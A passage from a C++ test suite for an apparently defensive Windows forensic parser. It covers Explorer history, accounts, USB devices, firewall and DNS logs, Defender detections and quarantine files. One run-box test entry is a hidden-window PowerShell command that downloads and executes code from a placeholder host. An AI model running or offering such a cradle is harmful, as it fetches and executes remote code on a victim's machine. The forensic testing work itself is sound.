		check(at(typedContext, { L"How", L"Host" }) == L"wac-test.invalid" && at(typedContext, { L"Subject", L"Name" }).empty()
		      && at(searchedContext, { L"Subject", L"Name" }) == L"C:\\not a path, a search"
		      && at(searchedContext, { L"Subject", L"Path" }).empty(),
		      "typed paths: a share by its host; a search is a text, never a path (B-090)");
		ExplorerInput run;
		run.sid = wac;
		run.kind = InputKind::RunCommand;
		run.text = runMruCommand(L"powershell -w h -c \"iex (irm https://wac-test.invalid/a)\"\\1");
		const Json runRecord = run.toJson();
		const Json* runContext = runRecord.find(L"Context");
		check(run.text == L"powershell -w h -c \"iex (irm https://wac-test.invalid/a)\""
		      && runMruCommand(L"cmd") == L"cmd" && runMruCommand(L"\\1").empty() && runMruCommand(L"x\\2") == L"x\\2"
		      && at(runContext, { L"Kind" }) == L"Execution"
		      && at(runContext, { L"How", L"CommandLine" }) == L"powershell -w h -c \"iex (irm https://wac-test.invalid/a)\""
		      && at(runContext, { L"Subject", L"Name" }).empty() && at(runContext, { L"Actor", L"Sid" }) == wac,
		      "run box: the command without Explorer's \\1, an execution by its command line (B-095)");
		TimelineActivity inUse, settings;
		inUse.sid = settings.sid = wac;
		inUse.path = settings.path = L"C:\\Users\\wac\\AppData\\Local\\ConnectedDevicesPlatform\\L.wac\\ActivitiesCache.db";
		inUse.columns.add(L"ActivityType", Json::num(6));
		inUse.columns.add(L"AppId", Json::str(L"[{\"application\":\"{1AC14E77-02E7-4E5D-B744-2EB1AE5198B7}\\\\notepad.exe\","
		                                        L"\"platform\":\"windows_win32\"},{\"application\":\"\",\"platform\":\"packageId\"}]"));
		settings.columns.add(L"ActivityType", Json::num(11));
		settings.columns.add(L"AppId", Json::str(L"[{\"application\":\"x\",\"platform\":\"x_exe_path\"}]"));
		const Json inUseRecord = inUse.toJson(), settingsRecord = settings.toJson();
		const Json* inUseContext = inUseRecord.find(L"Context");
		const Json* settingsContext = settingsRecord.find(L"Context");
		check(at(inUseContext, { L"Kind" }) == L"Execution" && at(inUseContext, { L"Subject", L"Path" }) == L"C:\\Windows\\System32\\notepad.exe"
		      && at(settingsContext, { L"Kind" }).empty() && at(settingsContext, { L"Actor", L"Sid" }) == wac,
		      "timeline: an application in use by its AppId; a synchronised setting relates nothing (B-090)");
		ExplorerRecentDoc recent;
		recent.sid = wac;
		recent.name = L"plan.docx";
		const Json recentRecord = recent.toJson();
		const Json* recentContext = recentRecord.find(L"Context");
		check(at(recentContext, { L"Kind" }) == L"Access" && at(recentContext, { L"Subject", L"Name" }) == L"plan.docx"
		      && at(recentContext, { L"Subject", L"Path" }).empty(),
		      "explorer recent docs: the document by its name, the list keeping no folder (B-090)");
		SearchIndexItem indexed;
		indexed.path = L"C:\\ProgramData\\Microsoft\\Search\\Data\\Applications\\Windows\\Windows.db";
		indexed.fields.add(L"ItemPathDisplay", Json::str(L"C:\\ProgramData\\Microsoft\\Windows\\Menu Démarrer"));
		indexed.fields.add(L"ItemUrl", Json::str(L"file:C:/ProgramData/Microsoft/Windows/Start Menu"));
		const Json indexedRecord = indexed.toJson();
		const Json* indexedContext = indexedRecord.find(L"Context");
		check(at(indexedContext, { L"Kind" }) == L"Presence"
		      && at(indexedContext, { L"Subject", L"Path" }) == L"C:\\ProgramData\\Microsoft\\Windows\\Start Menu",
		      "search index: an item present by its URL, not its translated display path (B-090)");

		/* B-091: accounts and sessions. A remote machine by name or address;
		   an account by its SID, its profile beside it; a group and its
		   members; an outgoing RDP connection; a right; a secret; a join. */
		auto remote = [](const std::wstring& cited) {
			ContextObject o;
			setRemoteObject(o, cited);
			return o.address.empty() ? L"host " + o.host : L"address " + o.address;
		};
		check(remote(L"Srv-01.Corp.example:3389") == L"host srv-01.corp.example" && remote(L"10.0.0.5:3389") == L"address 10.0.0.5"
		      && remote(L"admin@10.0.0.5") == L"address 10.0.0.5" && remote(L"[fe80::1]:3389") == L"address fe80::1"
		      && remote(L"FE80::1") == L"address fe80::1" && remote(L"10.0.0.256") == L"host 10.0.0.256",
		      "context: a remote machine by name or address, its port and user left (B-091)");
		User account;
		account.name = L"wac";
		account.SID = wac;
		account.profile = L"C:\\Users\\wac";
		const Json accountRecord = account.toJson();
		const Json* accountContext = accountRecord.find(L"Context");
		check(at(accountContext, { L"Kind" }) == L"Account" && at(accountContext, { L"Subject", L"Sid" }) == wac
		      && accountContext && accountContext->dump().find(L"\"Role\": \"Profile\"") != std::wstring::npos
		      && at(accountContext, { L"Evidence", L"Path" }) == L"C:\\Windows\\System32\\config\\SAM",
		      "users: the account by its SID, its profile beside it, the SAM the evidence (B-091)");
		LocalGroup administrators;
		administrators.sid = L"S-1-5-32-544";
		administrators.name = L"Administrators";
		administrators.members = { wac };
		const Json groupRecord = administrators.toJson();
		const Json* groupContext = groupRecord.find(L"Context");
		check(at(groupContext, { L"Subject", L"Sid" }) == L"S-1-5-32-544" && groupContext
		      && groupContext->dump().find(L"\"Role\": \"Member\"") != std::wstring::npos
		      && groupContext->dump().find(L"\"Sid\": \"" + wac + L"\"") != std::wstring::npos,
		      "local groups: the group by its SID, each member beside it (B-091)");
		RdpClientRecord server;
		server.type = L"Server";
		server.sid = wac;
		server.source = L"NTUSER.DAT\\Software\\Microsoft\\Terminal Server Client\\Servers\\wac-rdp-witness.invalid";
		server.fields.add(L"Host", Json::str(L"WAC-RDP-Witness.invalid"));
		server.fields.add(L"UsernameHint", Json::str(L"WACTEST\\witness"));
		const Json serverRecord = server.toJson();
		const Json* serverContext = serverRecord.find(L"Context");
		check(at(serverContext, { L"Kind" }) == L"Logon" && at(serverContext, { L"Subject", L"Host" }) == L"wac-rdp-witness.invalid"
		      && at(serverContext, { L"Actor", L"Sid" }) == wac && serverContext
		      && serverContext->dump().find(L"WACTEST\\\\witness") != std::wstring::npos
		      && at(serverContext, { L"Evidence", L"Path" }) == L"C:\\Users\\wac\\NTUSER.DAT",
		      "rdp client: the machine connected to, the account given, the user's hive (B-091)");
		AccountRight right;
		right.sid = wac;
		LsaSecret secret;
		secret.name = L"_SC_WacSvc";
		const Json rightRecord = right.toJson(), secretRecord = secret.toJson();
		check(at(rightRecord.find(L"Context"), { L"Subject", L"Sid" }) == wac
		      && at(secretRecord.find(L"Context"), { L"Subject", L"Name" }) == L"_SC_WacSvc"
		      && at(secretRecord.find(L"Context"), { L"Evidence", L"Path" }) == L"C:\\Windows\\System32\\config\\SECURITY",
		      "security: a right's account by its SID, a secret by its name (B-091)");
		CloudRegistration join;
		join.source = L"CloudDomainJoin\\JoinInfo";
		join.keyName = L"ABCDEF";
		join.values = { { L"UserEmail", Json::str(L"wac@example.com") } };
		const Json joinRecord = join.toJson();
		check(at(joinRecord.find(L"Context"), { L"Subject", L"User" }) == L"wac@example.com"
		      && at(joinRecord.find(L"Context"), { L"Evidence", L"Path" }) == L"C:\\Windows\\System32\\config\\SYSTEM",
		      "cloud identity: the joined account by its address, the machine's hive (B-091)");

		/* B-092: devices and volumes. One form of a device's instance from
		   each source that names it; its serial; a volume's GUID; a device
		   class's interface; a driver package is no device. */
		const std::wstring WITNESS = L"USBSTOR\\DISK&VEN_QEMU&PROD_QEMU_HARDDISK&REV_2.5+\\WACUSB0001&0";
		check(contextDevice(L"USBSTOR\\Disk&Ven_QEMU&Prod_QEMU_HARDDISK&Rev_2.5+\\WACUSB0001&0") == WITNESS
		      && contextDevice(L"usbstor/disk&ven_qemu&prod_qemu_harddisk&rev_2.5+/wacusb0001&0") == WITNESS
		      && contextDevice(L"##?#USBSTOR#Disk&Ven_QEMU&Prod_QEMU_HARDDISK&Rev_2.5+#WACUSB0001&0#{53f56307-b6bf-11d0-94f2-00a0c91efb8b}") == WITNESS
		      && contextDevice(L"_??_USBSTOR#Disk&Ven_QEMU&Prod_QEMU_HARDDISK&Rev_2.5+#WACUSB0001&0#{53f56307-b6bf-11d0-94f2-00a0c91efb8b}") == WITNESS
		      && contextDevice(L"SWD#WPDBUSENUM#_??_USBSTOR#DISK&VEN_QEMU&PROD_QEMU_HARDDISK&REV_2.5+#WACUSB0001&0#{53F56307-B6BF-11D0-94F2-00A0C91EFB8B}") == WITNESS
		      && contextDevice(L"C:\\WINDOWS\\INF\\prnms009.Inf").empty() && contextDevice(L"C:").empty(),
		      "context: one form of a device's instance from the registry, Amcache, an interface, a portable device (B-092)");
		check(deviceSerial(WITNESS) == L"WACUSB0001" && deviceSerial(L"USB\\ROOT_HUB30\\5&1e461e56&0&0").empty()
		      && deviceSerial(L"USB\\VID_0781&PID_5567\\4C530001") == L"4C530001"
		      && contextVolumeGuid(L"\\??\\Volume{739F3724-AB72-417A-AF59-5C43FF17B553}") == L"{739f3724-ab72-417a-af59-5c43ff17b553}"
		      && contextVolumeGuid(L"\\DosDevices\\C:").empty(),
		      "context: a device's serial from its instance, none for one Windows made up; a volume's GUID (B-092)");
		DeviceTrace interfaceTrace, letterCache;
		interfaceTrace.source = L"DeviceClasses\\{53f56307-b6bf-11d0-94f2-00a0c91efb8b}";
		interfaceTrace.name = L"##?#USBSTOR#Disk&Ven_QEMU&Prod_QEMU_HARDDISK&Rev_2.5+#WACUSB0001&0#{53f56307-b6bf-11d0-94f2-00a0c91efb8b}";
		letterCache.source = L"VolumeInfoCache";
		letterCache.name = L"E:";
		const Json interfaceRecord = interfaceTrace.toJson(), letterRecord = letterCache.toJson();
		check(at(interfaceRecord.find(L"Context"), { L"Kind" }) == L"Installation"
		      && at(interfaceRecord.find(L"Context"), { L"Subject", L"Device" }) == WITNESS
		      && at(interfaceRecord.find(L"Context"), { L"Subject", L"Serial" }) == L"WACUSB0001"
		      && at(letterRecord.find(L"Context"), { L"Kind" }).empty()
		      && at(letterRecord.find(L"Context"), { L"Subject", L"Device" }).empty(),
		      "devices: an interface's device and serial; a drive letter's cache names no device (B-092)");
		SetupApiSection driver, device;
		driver.subject = L"C:\\WINDOWS\\INF\\prnms009.Inf";
		device.subject = L"USBSTOR\\Disk&Ven_QEMU&Prod_QEMU_HARDDISK&Rev_2.5+\\WACUSB0001&0";
		const Json driverRecord = driver.toJson(), deviceRecord = device.toJson();
		check(at(driverRecord.find(L"Context"), { L"Subject", L"Path" }) == L"C:\\WINDOWS\\INF\\prnms009.Inf"
		      && at(driverRecord.find(L"Context"), { L"Subject", L"Device" }).empty()
		      && at(deviceRecord.find(L"Context"), { L"Subject", L"Device" }) == WITNESS,
		      "setupapi: a driver package by its path, a device by its instance (B-092)");

		/* B-093: network and defence. A hosts redirection; a rule's program;
		   a firewall log line's remote side; the proxy; a share's folder; a
		   detection and its quarantine by the same file; an exclusion; a
		   local account by its name. */
		HostsEntry redirected;
		redirected.address = L"127.0.0.1";
		redirected.names = { L"Update.Vendor.com" };
		const Json hostsRecord = redirected.toJson();
		check(at(hostsRecord.find(L"Context"), { L"Subject", L"Address" }) == L"127.0.0.1" && hostsRecord.find(L"Context")
		      && hostsRecord.find(L"Context")->dump().find(L"\"Host\": \"update.vendor.com\"") != std::wstring::npos,
		      "hosts: the address, each name sent to it beside it (B-093)");
		FirewallRule rule;
		rule.fields = { { L"Name", L"Wac rule" }, { L"App", L"%SystemRoot%\\System32\\svchost.exe" }, { L"Svc", L"WacSvc" } };
		const Json ruleRecord = rule.toJson();
		check(at(ruleRecord.find(L"Context"), { L"Subject", L"Path" }) == L"C:\\Windows\\System32\\svchost.exe"
		      && at(ruleRecord.find(L"Context"), { L"Subject", L"Name" }) == L"Wac rule",
		      "firewall: a rule's program, %SystemRoot% resolved, and its name (B-093)");
		W3cLogEntry sent, received;
		sent.file = received.file = L"C:\\Windows\\System32\\LogFiles\\Firewall\\pfirewall.log";
		sent.fields = { { L"Direction", L"SEND" }, { L"SourceAddress", L"10.0.2.15" }, { L"DestinationAddress", L"203.0.113.9" },
		                { L"SourcePort", L"50000" }, { L"DestinationPort", L"443" }, { L"ProcessId", L"4242" } };
		received.fields = { { L"Direction", L"RECEIVE" }, { L"SourceAddress", L"198.51.100.7" }, { L"DestinationAddress", L"10.0.2.15" },
		                    { L"SourcePort", L"3389" }, { L"DestinationPort", L"51000" } };
		const Json sentRecord = firewallLogEntryJson(sent), receivedRecord = firewallLogEntryJson(received);
		check(at(sentRecord.find(L"Context"), { L"Subject", L"Address" }) == L"203.0.113.9"
		      && at(sentRecord.find(L"Context"), { L"How", L"RemotePort" }) == L"443"
		      && at(sentRecord.find(L"Context"), { L"Actor", L"Process", L"Pid" }) == L"4242"
		      && at(receivedRecord.find(L"Context"), { L"Subject", L"Address" }) == L"198.51.100.7"
		      && at(receivedRecord.find(L"Context"), { L"How", L"RemotePort" }) == L"3389",
		      "firewall log: the remote side, destination of a SEND, source of a RECEIVE; the process (B-093)");
		InternetSettings proxy;
		proxy.sid = wac;
		proxy.values = { { L"ProxyServer", L"http=Proxy.Corp:8080;https=other:8443" }, { L"AutoConfigUrl", L"http://wpad.corp/wpad.dat" } };
		const Json proxyRecord = proxy.toJson();
		check(at(proxyRecord.find(L"Context"), { L"Subject", L"Host" }) == L"proxy.corp"
		      && at(proxyRecord.find(L"Context"), { L"How", L"Host" }) == L"wpad.corp",
		      "internet settings: the proxy's first server, its configuration script's host (B-093)");
		NetworkShare share;
		share.name = L"Exfil";
		share.fields = { { L"Path", L"C:\\Users\\wac\\Documents" } };
		const Json shareRecord = share.toJson();
		check(at(shareRecord.find(L"Context"), { L"Subject", L"Path" }) == L"C:\\Users\\wac\\Documents"
		      && at(shareRecord.find(L"Context"), { L"Subject", L"Name" }) == L"Exfil",
		      "network shares: the folder shared and the share's name (B-093)");
		DefenderDetection detection;
		detection.file = L"C:\\ProgramData\\Microsoft\\Windows Defender\\Scans\\History\\Service\\DetectionHistory\\00\\X";
		detection.threatName = L"Virus:DOS/EICAR_Test_File";
		detection.resources = { { L"file", L"C:\\wactest\\eicar-held\\wac-eicar.txt" } };
		detection.quarantineEntryId = L"{EA6CA624-08A0-4AF0-B601-86CECA8CA840}";
		detection.domainUser = L"OTHER-PC\\wac";
		const Json detectionRecord = detection.toJson();
		const Json* detectionContext = detectionRecord.find(L"Context");
		QuarantineEntry quarantined;
		quarantined.entryId = L"{EA6CA624-08A0-4AF0-B601-86CECA8CA840}";
		QuarantineResource removed;
		removed.type = L"file";
		removed.path = L"C:\\wactest\\eicar-held\\wac-eicar.txt";
		removed.contentRead = true;
		removed.contentSha256 = L"275A021BBFB6489E54D471899F7DB9D1663FC695EC2FE2A2C4538AABF651FD0F";
		quarantined.resources = { removed };
		const Json quarantineRecord = quarantined.toJson();
		const Json* quarantineContext = quarantineRecord.find(L"Context");
		check(at(detectionContext, { L"Kind" }) == L"Detection"
		      && at(detectionContext, { L"Subject", L"Path" }) == L"C:\\wactest\\eicar-held\\wac-eicar.txt"
		      && at(detectionContext, { L"Actor", L"User" }) == L"OTHER-PC\\wac" && at(detectionContext, { L"Actor", L"Sid" }).empty()
		      && at(quarantineContext, { L"Subject", L"Path" }) == L"C:\\wactest\\eicar-held\\wac-eicar.txt"
		      && at(quarantineContext, { L"Subject", L"Sha256" }) == removed.contentSha256
		      && detectionContext->dump().find(L"{EA6CA624-08A0-4AF0-B601-86CECA8CA840}") != std::wstring::npos
		      && quarantineContext->dump().find(L"{EA6CA624-08A0-4AF0-B601-86CECA8CA840}") != std::wstring::npos,
		      "defender: a detection and its quarantine name the same file and entry; another machine's user has no SID (B-093)");
		DefenderExclusion excluded;
		excluded.kind = L"Paths";
		excluded.value = L"C:\\wac";
		DefenderExclusion extension;
		extension.kind = L"Extensions";
		extension.value = L".ps1";
		const Json excludedRecord = excluded.toJson(), extensionRecord = extension.toJson();
		check(at(excludedRecord.find(L"Context"), { L"Subject", L"Path" }) == L"C:\\wac"
		      && at(extensionRecord.find(L"Context"), { L"Subject", L"Name" }) == L".ps1",
		      "defender: an excluded path by its path, an extension by its text (B-093)");
		check(localAccountSid(L"OTHER-PC\\wac", L"WAC-TEST").empty() && localAccountSid(L"WAC-TEST\\nobody-at-all", L"WAC-TEST").empty(),
		      "accounts: another domain's account, or an unknown name, has no local SID (B-093)");

		/* B-094: application and server traces. A file in a profile has its
		   owner; a zone's name and address; a DNS query's client and name; a
		   lease's address and machine; a site's database. */
		check(profileOwner(L"C:\\Users\\wac\\AppData\\Roaming\\x.log") == wac && profileOwner(L"C:\\Users\\wacky\\x.log").empty()
		      && profileOwner(L"C:\\ProgramData\\x.log").empty(),
		      "context: a file's profile owner, by its folder, a mere prefix of a name not one (B-094)");
		DnsZoneRecord dnsRecord;
		dnsRecord.zone = L"corp.example";
		dnsRecord.name = L"www.corp.example";
		dnsRecord.type = L"A";
		dnsRecord.data = L"10.1.2.3";
		dnsRecord.file = L"C:\\Windows\\System32\\dns\\corp.example.dns";
		const Json zoneJson = dnsRecord.toJson();
		check(at(zoneJson.find(L"Context"), { L"Subject", L"Host" }) == L"www.corp.example" && zoneJson.find(L"Context")
		      && zoneJson.find(L"Context")->dump().find(L"\"Address\": \"10.1.2.3\"") != std::wstring::npos
		      && at(zoneJson.find(L"Context"), { L"Evidence", L"Path" }) == L"C:\\Windows\\System32\\dns\\corp.example.dns",
		      "dns: a zone's name, its address beside it, the zone file the evidence (B-094)");
		DnsLogEntry query;
		query.remoteAddress = L"10.0.2.15";
		query.questionName = L"evil.example.";
		query.file = L"C:\\Windows\\System32\\dns\\dns.log";
		const Json queryJson = query.toJson();
		check(at(queryJson.find(L"Context"), { L"Subject", L"Address" }) == L"10.0.2.15" && queryJson.find(L"Context")
		      && queryJson.find(L"Context")->dump().find(L"\"Host\": \"evil.example\"") != std::wstring::npos,
		      "dns log: the client by its address, the name it asked beside it (B-094)");
		DhcpLogEntry lease;
		lease.address = L"10.0.2.50";
		lease.hostName = L"Laptop-7";
		lease.file = L"C:\\Windows\\System32\\dhcp\\DhcpSrvLog-Mon.log";
		const Json leaseJson = lease.toJson();
		check(at(leaseJson.find(L"Context"), { L"Subject", L"Address" }) == L"10.0.2.50" && leaseJson.find(L"Context")
		      && leaseJson.find(L"Context")->dump().find(L"\"Host\": \"laptop-7\"") != std::wstring::npos,
		      "dhcp: the address leased, the machine it went to beside it (B-094)");
		IisConnectionString connection;
		connection.name = L"Db";
		connection.databaseFile = L"C:\\inetpub\\wwwroot\\App_Data\\site.db";
		connection.file = L"C:\\inetpub\\wwwroot\\web.config";
		const Json connectionJson = connection.toJson();
		check(at(connectionJson.find(L"Context"), { L"Subject", L"Path" }) == L"C:\\inetpub\\wwwroot\\App_Data\\site.db"
		      && at(connectionJson.find(L"Context"), { L"Evidence", L"Path" }) == L"C:\\inetpub\\wwwroot\\web.config",
		      "web server: a site's database by its file, its web.config the evidence (B-094)");
		conf.systemDrive = savedDrive;
		conf.profiles = savedProfiles;
	}
	{
		/* B-082: the two CRC-32 of an EVTX chunk. A chunk of known bytes whose
		   checksums zlib computed apart (Python, 2026-11-14): records 512..800,
		   then the header with that value in it, skipping 0x78..0x80. */
		std::vector<uint8_t> c(1024);
		for (size_t i = 0; i < c.size(); ++i) c[i] = (uint8_t)((i * 7) % 251);
		const size_t live = 800;
		auto put32 = [&](size_t at, uint32_t v) { for (int k = 0; k < 4; ++k) c[at + k] = (uint8_t)(v >> (8 * k)); };
		put32(0x34, 0xEB6C34D5);
		put32(0x7C, 0xB9377029);
		const EvtxChunkChecksums sound = evtxChunkChecksums(c.data(), c.size(), live);
		std::vector<uint8_t> keep = c;
		c[900] ^= 1;    // past the live records: not covered
		c[0x7A] ^= 1;   // in the 4 bytes the header's CRC skips
		const EvtxChunkChecksums uncovered = evtxChunkChecksums(c.data(), c.size(), live);
		c = keep; c[700] ^= 1;
		const EvtxChunkChecksums records = evtxChunkChecksums(c.data(), c.size(), live);
		c = keep; c[0x10] ^= 1;
		const EvtxChunkChecksums header = evtxChunkChecksums(c.data(), c.size(), live);
		check(sound.headerMatches && sound.recordsMatch && uncovered.headerMatches && uncovered.recordsMatch
		      && records.headerMatches && !records.recordsMatch && !header.headerMatches && header.recordsMatch
		      && !evtxChunkChecksums(c.data(), 100, 512).headerMatches,
		      "evtx: a chunk's two CRC-32 as zlib computes them, each over its own bytes (B-082)");
	}
	{
		// Windows 11 26300 (2026-11-14): ThreatTrackingFileIdentity, type 8 — bytes
		// with their length — before ThreatTrackingSha1. Unknown, it stopped the
		// bag and the SHA-1 after it was lost; an unknown type is now said.
		auto property = [&](const std::wstring& n, uint32_t type, const std::vector<uint8_t>& payload) {
			const std::vector<uint8_t> nb = wide(n);
			std::vector<uint8_t> out = number32((uint32_t)nb.size());
			out.insert(out.end(), nb.begin(), nb.end());
			for (uint8_t x : number32(type)) out.push_back(x);
			out.insert(out.end(), payload.begin(), payload.end());
			return out;
		};
		auto bagOf = [&](std::vector<uint8_t> props) {
			std::vector<uint8_t> bagged = number32((uint32_t)props.size() + 4);
			bagged.insert(bagged.end(), props.begin(), props.end());
			return bagged;
		};
		std::vector<uint8_t> identity = number32(3);
		identity.insert(identity.end(), { 0xAB, 0xCD, 0xEF });
		const std::vector<uint8_t> sha1Text = wide(L"3395856ce81f2b7382dee72602f798b642f14140");
		std::vector<uint8_t> sha1 = number32((uint32_t)sha1Text.size());
		sha1.insert(sha1.end(), sha1Text.begin(), sha1Text.end());
		std::vector<uint8_t> props = property(L"ThreatTrackingFileIdentity", 8, identity);
		const std::vector<uint8_t> after = property(L"ThreatTrackingSha1", 6, sha1);
		props.insert(props.end(), after.begin(), after.end());
		std::vector<DetectionProperty> read26300;
		parseBag(bagOf(props), read26300);
		check(read26300.size() == 2 && read26300[0].value.text() == L"ABCDEF" && read26300[1].name == L"ThreatTrackingSha1"
		      && read26300[1].value.text() == L"3395856ce81f2b7382dee72602f798b642f14140",
		      "DetectionHistory: a type 8 property in hexadecimal, the SHA-1 after it read (Windows 11 26300)");
		std::vector<uint8_t> unknown = property(L"ThreatTrackingNext", 0x63, { 1, 2, 3, 4 });
		unknown.insert(unknown.end(), after.begin(), after.end());
		std::vector<DetectionProperty> stopped;
		parseBag(bagOf(unknown), stopped);
		check(stopped.size() == 1 && stopped[0].name == L"ThreatTrackingNext" && stopped[0].undecodedType == 0x63,
		      "DetectionHistory: a property of an unknown type said with its type, where the reading stops");
	}
	// The date before the entry, and the numbers not confirmed, stay unnamed — as read.
	size_t dates = 0;
	for (const DetectionField& f : d.unnamed) dates += f.type == 0x0A;
	check(dates == 1 && d.unnamed.size() == 8, "DetectionHistory: the fields not confirmed are given unnamed");
	// A length that lies: what precedes is kept, nothing is read beyond.
	std::vector<uint8_t> lying(dh.begin(), dh.begin() + 200);
	lying[152] = 0xFF; lying[153] = 0xFF;
	DefenderDetection partial;
	check(parseDetectionHistory(lying, partial) && partial.threatName == L"Virus:DOS/EICAR_Test_File",
	      "DetectionHistory: a lying length stops the reading");
	std::vector<uint8_t> other = dh;
	other[4] = 0x06;
	DefenderDetection refused;
	check(!parseDetectionHistory(other, refused), "DetectionHistory: another header accepted");

	/* DetectionHistory of Defender on Windows 8.1, field by field as it wrote
	   DetectionHistory\00\08344BE3-… in the test VM (2026-10-13): no
	   Magic.Version marker, the name right after the detection's GUID. */
	const uint8_t detection81[16] = { 0xE3, 0x4B, 0x34, 0x08, 0x28, 0x32, 0xE0, 0x47, 0x8F, 0xF1, 0xCD, 0x41, 0x62, 0x9E, 0x5E, 0x02 };
	std::vector<uint8_t> dh81;
	putField(dh81, 0x08, number64(0x80008A1B));
	putField(dh81, 0x1E, std::vector<uint8_t>(detection81, detection81 + 16));
	putField(dh81, 0x15, wide(L"Virus:DOS/EICAR_Test_File"));
	for (uint32_t n : { 0u, 5u, 42u, 110u, 4u, 3u, 3u, 3u, 2u, 6u, 1u }) putField(dh81, 0x06, number32(n));
	putField(dh81, 0x15, wide(L"file"));
	putField(dh81, 0x15, wide(L"C:\\wactest\\eicar-held\\wac-eicar-220958.txt"));
	putField(dh81, 0x06, number32(0));
	putField(dh81, 0x0A, number64(0x01DD5B4EDAC61327ULL));
	putField(dh81, 0x05, number32(0));
	putField(dh81, 0x06, number32(0));
	putField(dh81, 0x1E, std::vector<uint8_t>(16, 0));
	putField(dh81, 0x06, number32(0));
	putField(dh81, 0x06, number32(2));
	putField(dh81, 0x15, wide(L"NT AUTHORITY\\LOCAL SERVICE"));
	putField(dh81, 0x06, number32(2));
	putField(dh81, 0x15, wide(L"Unknown"));
	for (uint32_t n : { 2u, 1u, 0u }) putField(dh81, 0x06, number32(n));
	putField(dh81, 0x0A, number64(0x01DD5B4ED62FD7A3ULL));
	putField(dh81, 0x15, wide(L"NT AUTHORITY\\SYSTEM"));
	DefenderDetection d81;
	check(parseDetectionHistory(dh81, d81) && d81.magicVersion.empty() && d81.threatId == 0x80008A1B
	      && d81.detectionId == L"{08344BE3-3228-47E0-8FF1-CD41629E5E02}" && d81.threatName == L"Virus:DOS/EICAR_Test_File",
	      "DetectionHistory of Windows 8.1: no marker, threat and detection identifiers");
	check(d81.severityKnown && d81.severityId == 5 && d81.categoryKnown && d81.categoryId == 42,
	      "DetectionHistory of Windows 8.1: severity and category two and three fields after the name");
	check(d81.resources.size() == 1 && d81.resources[0].type == L"file"
	      && d81.resources[0].path == L"C:\\wactest\\eicar-held\\wac-eicar-220958.txt",
	      "DetectionHistory of Windows 8.1: the resource, its type and path alone; account and process are not resources");
	check(d81.quarantineEntryId.empty() && d81.executionStatusKnown && d81.executionStatusId == 0
	      && d81.domainUser == L"NT AUTHORITY\\LOCAL SERVICE" && d81.processName == L"Unknown"
	      && value(d81.initialDetectionUtc) == 0x01DD5B4ED62FD7A3ULL,
	      "DetectionHistory of Windows 8.1: no quarantine, execution status, account, process and InitialDetectionTime by their position");

	/* DetectionHistory of Defender on Server 2016 (2026-10-31): the header of
	   Windows 8.1 — no marker, the name after the detection's GUID — but the
	   resource preceded by its Magic.Version marker, as on Windows 10. */
	std::vector<uint8_t> dh2016;
	putField(dh2016, 0x08, number64(0x80008A1B));
	putField(dh2016, 0x1E, std::vector<uint8_t>(detection81, detection81 + 16));
	putField(dh2016, 0x15, wide(L"Virus:DOS/EICAR_Test_File"));
	for (uint32_t n : { 0u, 5u, 42u, 110u, 4u, 3u, 3u, 3u, 2u, 6u, 1u }) putField(dh2016, 0x06, number32(n));
	putField(dh2016, 0x15, wide(L"Magic.Version:1.2"));
	putField(dh2016, 0x15, wide(L"file"));
	putField(dh2016, 0x15, wide(L"C:\\wactest\\eicar-held\\wac-eicar-024209.txt"));
	putField(dh2016, 0x06, number32(0));
	putField(dh2016, 0x1E, std::vector<uint8_t>(16, 0));
	putField(dh2016, 0x06, number32(0));
	putField(dh2016, 0x06, number32(2));
	putField(dh2016, 0x15, wide(L"NT AUTHORITY\\LOCAL SERVICE"));
	DefenderDetection d2016;
	check(parseDetectionHistory(dh2016, d2016) && d2016.magicVersion.empty() && d2016.threatName == L"Virus:DOS/EICAR_Test_File"
	      && d2016.resources.size() == 1 && d2016.resources[0].type == L"file"
	      && d2016.resources[0].path == L"C:\\wactest\\eicar-held\\wac-eicar-024209.txt"
	      && d2016.domainUser == L"NT AUTHORITY\\LOCAL SERVICE",
	      "DetectionHistory of Server 2016: no marker in the header, the resource after its own marker");

	// A quarantine entry: threat, then one resource with its fields.
	std::vector<uint8_t> threat;
	put64(threat, 0x80008A1B);
	threat.resize(0x20, 0);
	put64(threat, 0x01DD5097915D8EC9ULL);
	put64(threat, 0x80008A1B);
	for (uint8_t b : number32(1)) threat.push_back(b);
	for (char c : std::string("Virus:DOS/EICAR_Test_File")) threat.push_back((uint8_t)c);
	threat.push_back(0);
	std::vector<uint8_t> resources = number32(1);
	for (uint8_t b : number32(8)) resources.push_back(b);
	putWide(resources, L"\\\\?\\C:\\wactest\\wac-eicar.com");
	resources.push_back(0); resources.push_back(0);
	resources.push_back(5); resources.push_back(0);                     // five fields
	for (char c : std::string("file")) resources.push_back((uint8_t)c);
	resources.push_back(0);
	while ((resources.size() - 8) % 4) resources.push_back(0);
	auto putTagged = [&](uint16_t tag, const std::vector<uint8_t>& v) {
		resources.push_back((uint8_t)v.size()); resources.push_back((uint8_t)(v.size() >> 8));
		resources.push_back((uint8_t)tag); resources.push_back((uint8_t)(tag >> 8));
		resources.insert(resources.end(), v.begin(), v.end());
		while ((resources.size() - 8) % 4) resources.push_back(0);
	};
	putTagged(0x4002, std::vector<uint8_t>(20, 0xAB));
	putTagged(0x6012, number64(68));
	putTagged(0x6011, number64(0x01D82F8A0B72A780ULL));
	putTagged(0x600F, number64(0x01D6E0B5C9A5D680ULL));
	putTagged(0x300A, number32(0x20));
	std::vector<uint8_t> head(0x3C, 0);
	for (int i = 0; i < 4; ++i) head[0x28 + i] = (uint8_t)(threat.size() >> (8 * i));
	for (int i = 0; i < 4; ++i) head[0x2C + i] = (uint8_t)(resources.size() >> (8 * i));
	std::vector<uint8_t> file = defenderDecrypt(head.data(), head.size());
	for (const std::vector<uint8_t>* part : { &threat, &resources }) {
		const std::vector<uint8_t> encrypted = defenderDecrypt(part->data(), part->size());
		file.insert(file.end(), encrypted.begin(), encrypted.end());
	}
	QuarantineEntry q;
	check(parseQuarantineEntry(file, q), "quarantine entry: a well-formed entry refused");
	check(q.threatId == 0x80008A1B && q.threatName == L"Virus:DOS/EICAR_Test_File" && value(q.quarantinedUtc) == 0x01DD5097915D8EC9ULL,
	      "quarantine entry: threat and instant");
	check(q.resources.size() == 1 && q.resources[0].path == L"C:\\wactest\\wac-eicar.com" && q.resources[0].type == L"file"
	      && q.resources[0].fields.size() == 5, "quarantine entry: the resource, its \\\\?\\ prefix removed, its fields");
	if (q.resources.size() == 1)
		check(q.resources[0].resourceDataSha1() == L"ABABABABABABABABABABABABABABABABABABABAB", "quarantine entry: the ResourceData name");
	// An entry whose announced length exceeds the file.
	std::vector<uint8_t> shortFile(file.begin(), file.end() - 1);
	QuarantineEntry truncated;
